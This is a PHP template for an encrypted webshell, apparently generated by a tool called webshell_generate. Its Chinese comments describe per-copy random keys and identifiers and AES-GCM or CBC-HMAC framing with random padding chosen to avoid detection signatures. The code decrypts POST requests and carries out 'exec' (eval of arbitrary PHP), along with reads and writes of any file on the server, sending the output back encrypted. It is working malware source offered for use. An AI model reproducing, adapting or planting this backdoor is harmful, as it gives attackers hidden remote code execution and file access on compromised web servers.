<?php
/**
 * POJUN 加密马（phpenc）—— 配套驱动 shellgen/enc。
 *
 * 由 webshell_generate 生成：会话密钥每份独立随机，函数名/变量名每份随机化。
 * 保留可读性与注释是有意为之——交给操作者审计，不做 eval 套娃那类高特征形态。
 *
 * 协议（请求/响应同构）：
 *   body   = base64( nonce || ciphertext || tag )
 *   明文帧 = padLen(1B) || 随机填充(0~64B) || JSON
 *   请求   {"op":"exec|probe|read|write", ...}
 *   响应   {"ok":bool,"out":base64,"err":"...","mode":"gcm|cbc"}
 *
 * 加密：优先 AES-256-GCM（PHP 7.1+ openssl），目标不支持时降级
 * AES-256-CBC + HMAC-SHA256（encrypt-then-MAC，先验 MAC 再解密）。
 * 子密钥由主密钥加域分隔串派生。
 */

${{.VKey}} = base64_decode('{{.KeyB64}}');
${{.VMethods}} = function_exists('openssl_get_cipher_methods') ? openssl_get_cipher_methods() : array();
${{.VMode}} = in_array('aes-256-gcm', ${{.VMethods}}, true) ? 'gcm' : 'cbc';

function {{.FDec}}($k, $m, $b64) {
    $raw = base64_decode($b64, true);
    if ($raw === false) { return false; }
    if ($m === 'gcm') {
        if (strlen($raw) < 12 + 16 + 1) { return false; }
        $iv  = substr($raw, 0, 12);
        $tag = substr($raw, -16);
        $ct  = substr($raw, 12, -16);
        $pt  = @openssl_decrypt($ct, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $iv, $tag);
        return ($pt === false) ? false : $pt;
    }
    if (strlen($raw) < 16 + 32 + 1) { return false; }
    $iv  = substr($raw, 0, 16);
    $mac = substr($raw, -32);
    $ct  = substr($raw, 16, -32);
    $km  = hash('sha256', $k . 'pojun-mac-v1', true);
    if (!hash_equals($mac, hash_hmac('sha256', $iv . $ct, $km, true))) { return false; }
    $ke = hash('sha256', $k . 'pojun-enc-v1', true);
    $pt = @openssl_decrypt($ct, 'aes-256-cbc', $ke, OPENSSL_RAW_DATA, $iv);
    return ($pt === false) ? false : $pt;
}

function {{.FEnc}}($k, $m, $pt) {
    if ($m === 'gcm') {
        $iv  = random_bytes(12);
        $tag = '';
        $ct  = openssl_encrypt($pt, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $iv, $tag);
        if ($ct === false) { return ''; }
        return base64_encode($iv . $ct . $tag);
    }
    $iv = random_bytes(16);
    $ke = hash('sha256', $k . 'pojun-enc-v1', true);
    $ct = openssl_encrypt($pt, 'aes-256-cbc', $ke, OPENSSL_RAW_DATA, $iv);
    if ($ct === false) { return ''; }
    $km  = hash('sha256', $k . 'pojun-mac-v1', true);
    $mac = hash_hmac('sha256', $iv . $ct, $km, true);
    return base64_encode($iv . $ct . $mac);
}

function {{.FFrame}}($p) {
    $n = random_int(0, 64);
    return chr($n) . ($n > 0 ? random_bytes($n) : '') . $p;
}

function {{.FUnframe}}($f) {
    if (strlen($f) < 1) { return false; }
    $n = ord($f[0]);
    if (strlen($f) < 1 + $n) { return false; }
    return substr($f, 1 + $n);
}

${{.VResp}} = array('ok' => false, 'out' => '', 'err' => '', 'mode' => ${{.VMode}});
${{.VPlain}} = {{.FDec}}(${{.VKey}}, ${{.VMode}}, file_get_contents('php://input'));
if (${{.VPlain}} === false) {
    ${{.VResp}}['err'] = 'decrypt failed';
} else {
    ${{.VJson}} = {{.FUnframe}}(${{.VPlain}});
    ${{.VReq}} = (${{.VJson}} === false) ? null : json_decode(${{.VJson}}, true);
    if (!is_array(${{.VReq}})) {
        ${{.VResp}}['err'] = 'bad frame';
    } else {
        ${{.VOp}} = isset(${{.VReq}}['op']) ? ${{.VReq}}['op'] : '';
        if (${{.VOp}} === 'probe') {
            ${{.VResp}}['ok'] = true;
            ${{.VResp}}['out'] = isset(${{.VReq}}['s']) ? ${{.VReq}}['s'] : '';
        } elseif (${{.VOp}} === 'exec') {
            ${{.VCode}} = base64_decode(isset(${{.VReq}}['code']) ? ${{.VReq}}['code'] : '', true);
            ob_start();
            try {
                eval((${{.VCode}} === false) ? '' : ${{.VCode}});
                ${{.VResp}}['ok'] = true;
            } catch (Throwable ${{.VT}}) {
                ${{.VResp}}['err'] = 'eval: ' . ${{.VT}}->getMessage();
            }
            ${{.VResp}}['out'] = base64_encode(ob_get_clean());
        } elseif (${{.VOp}} === 'read') {
            ${{.VData}} = @file_get_contents(base64_decode(isset(${{.VReq}}['path']) ? ${{.VReq}}['path'] : ''));
            if (${{.VData}} === false) {
                ${{.VResp}}['err'] = 'read failed';
            } else {
                ${{.VResp}}['ok'] = true;
                ${{.VResp}}['out'] = base64_encode(${{.VData}});
            }
        } elseif (${{.VOp}} === 'write') {
            ${{.VFlag}} = (isset(${{.VReq}}['app']) && ${{.VReq}}['app'] === '1') ? FILE_APPEND : 0;
            ${{.VR}} = @file_put_contents(
                base64_decode(isset(${{.VReq}}['path']) ? ${{.VReq}}['path'] : ''),
                base64_decode(isset(${{.VReq}}['data']) ? ${{.VReq}}['data'] : ''),
                ${{.VFlag}});
            if (${{.VR}} === false) {
                ${{.VResp}}['err'] = 'write failed';
            } else {
                ${{.VResp}}['ok'] = true;
                ${{.VResp}}['out'] = base64_encode((string)${{.VR}});
            }
        } else {
            ${{.VResp}}['err'] = 'unknown op';
        }
    }
}
echo {{.FEnc}}(${{.VKey}}, ${{.VMode}}, {{.FFrame}}(json_encode(${{.VResp}})));
